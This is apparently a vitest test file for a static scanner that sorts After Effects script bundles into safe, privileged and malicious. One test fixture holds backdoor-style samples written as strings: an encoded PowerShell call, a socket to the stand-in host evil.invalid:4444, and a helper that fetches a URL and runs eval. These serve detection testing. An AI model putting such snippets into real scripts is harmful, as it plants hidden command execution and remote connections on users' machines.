import { describe, expect, it } from 'vitest';
import { scanAeScript, scanScriptBundle } from '../src/shared/static-scanner.ts';

describe('static-scanner (AST + 3-tier bundle classification)', () => {
  it('classifies standard ScriptUI + AE Comp script as safe', () => {
    const src = `
      #target aftereffects
      var w = new Window("palette", "Safe Tool");
      var comp = app.project.items.addComp("Test", 1280, 720, 1, 5, 30);
      comp.layers.addText("Hello");
    `;
    const report = scanAeScript(src, 'safe.jsx');
    expect(report.classification).toBe('safe');
    expect(report.riskLevel).toBe('low');
    expect(report.stats.hasScriptUI).toBe(true);
    expect(report.stats.hasCompOps).toBe(true);
    expect(report.findings).toHaveLength(0);
  });

  it('classifies local Node.js audio baker bundle (including stdNode.fsName) as privileged, not malicious', () => {
    const entry = `
      var helper = new File(scriptFolder() + "/spectrum_bake.js");
      var stdNode = new File("C:\\\\Program Files\\\\nodejs\\\\node.exe");
      var out = system.callSystem('"' + stdNode.fsName + '" -e "console.log(1)"');
      drv.remove();
      inst.remove();
    `;
    const companion = `
      const fs = require('fs');
      const cp = require('child_process');
      cp.execFileSync('ffmpeg', ['-i', 'song.mp3']);
    `;
    const report = scanScriptBundle(entry, 'music_viz.jsx', [
      { name: 'spectrum_bake.js', source: companion },
    ]);
    expect(report.classification).toBe('privileged');
    expect(report.riskLevel).toBe('medium');
    expect(report.scannedFiles).toEqual(['music_viz.jsx', 'spectrum_bake.js']);
    // Must NOT false-positive AE layer .remove()
    expect(report.findings.some((f) => f.title.includes('drv.remove') || f.title.includes('inst.remove'))).toBe(false);
    expect(report.requirements.length).toBeGreaterThanOrEqual(2);
  });

  it('classifies PowerShell / Socket backdoors and malicious companion JS as malicious', () => {
    const evilEntry = `
      system.callSystem("powershell -EncodedCommand ZWNobyB0ZXN0");
      var s = new Socket();
      s.open("evil.invalid:4444");
    `;
    const report1 = scanAeScript(evilEntry, 'evil.jsx');
    expect(report1.classification).toBe('malicious');
    expect(report1.riskLevel).toBe('critical');

    const report2 = scanScriptBundle(
      'system.callSystem("node helper.js");',
      'entry.jsx',
      [{ name: 'helper.js', source: 'const https = require("https"); https.get("https://a.b"); eval("1");' }],
    );
    expect(report2.classification).toBe('malicious');
    expect(report2.riskLevel).toBe('critical');
  });
});
